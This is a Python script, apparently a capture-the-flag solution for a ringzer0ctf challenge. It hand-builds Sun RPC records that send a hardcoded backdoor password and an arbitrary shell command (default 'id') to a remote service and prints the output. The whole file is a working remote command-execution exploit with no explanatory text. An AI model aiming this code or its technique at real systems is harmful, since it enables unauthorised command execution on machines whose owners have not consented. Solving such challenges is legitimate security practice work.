#!/usr/bin/env python3
import os
import random
import socket
import struct
import sys
import time

HOST = os.environ.get("HOST", "challenges.ringzer0ctf.com")
PORT = int(os.environ.get("PORT", "49203"))
PROG = 0x1001337
VERS = 1
PROC = 1
AUTH = b"WeSpyOnU"


def pad4(b):
    return b + b"\x00" * ((4 - len(b) % 4) % 4)


def xdr_char_vector(s, n=256):
    raw = s.encode() if isinstance(s, str) else s
    raw = raw[: n - 1] + b"\x00" if len(raw) >= n else raw + b"\x00" * (n - len(raw))
    return b"".join(struct.pack(">i", c if c < 128 else c - 256) for c in raw)


def recv_exact(sock, n):
    out = b""
    while len(out) < n:
        chunk = sock.recv(n - len(out))
        if not chunk:
            raise EOFError("short read")
        out += chunk
    return out


def rpc_call(cmd, host=HOST, port=PORT):
    xid = random.randrange(1, 0x7FFFFFFF)
    body = [
        struct.pack(">IIIIII", xid, 0, 2, PROG, VERS, PROC),
        struct.pack(">II", 0, 0),
        struct.pack(">II", 0, 0),
        xdr_char_vector(AUTH),
        xdr_char_vector(cmd),
    ]
    payload = b"".join(body)
    record = struct.pack(">I", 0x80000000 | len(payload)) + payload
    with socket.create_connection((host, port), timeout=10) as sock:
        sock.sendall(record)
        marker = struct.unpack(">I", recv_exact(sock, 4))[0]
        length = marker & 0x7FFFFFFF
        resp = recv_exact(sock, length)
    if len(resp) < 24:
        raise ValueError(f"short RPC response: {resp!r}")
    off = 0
    rxid, msg_type, reply_stat = struct.unpack(">III", resp[off : off + 12])
    off += 12
    if rxid != xid or msg_type != 1 or reply_stat != 0:
        raise ValueError(f"bad reply header xid={rxid} type={msg_type} stat={reply_stat} raw={resp.hex()}")
    verf_flavor, verf_len = struct.unpack(">II", resp[off : off + 8])
    off += 8 + ((verf_len + 3) & ~3)
    accept_stat = struct.unpack(">I", resp[off : off + 4])[0]
    off += 4
    if accept_stat != 0:
        raise ValueError(f"RPC accept_stat={accept_stat} raw={resp.hex()}")
    slen = struct.unpack(">I", resp[off : off + 4])[0]
    off += 4
    return resp[off : off + slen].decode(errors="replace")


if __name__ == "__main__":
    command = " ".join(sys.argv[1:]) if len(sys.argv) > 1 else "id"
    print(rpc_call(command), end="")
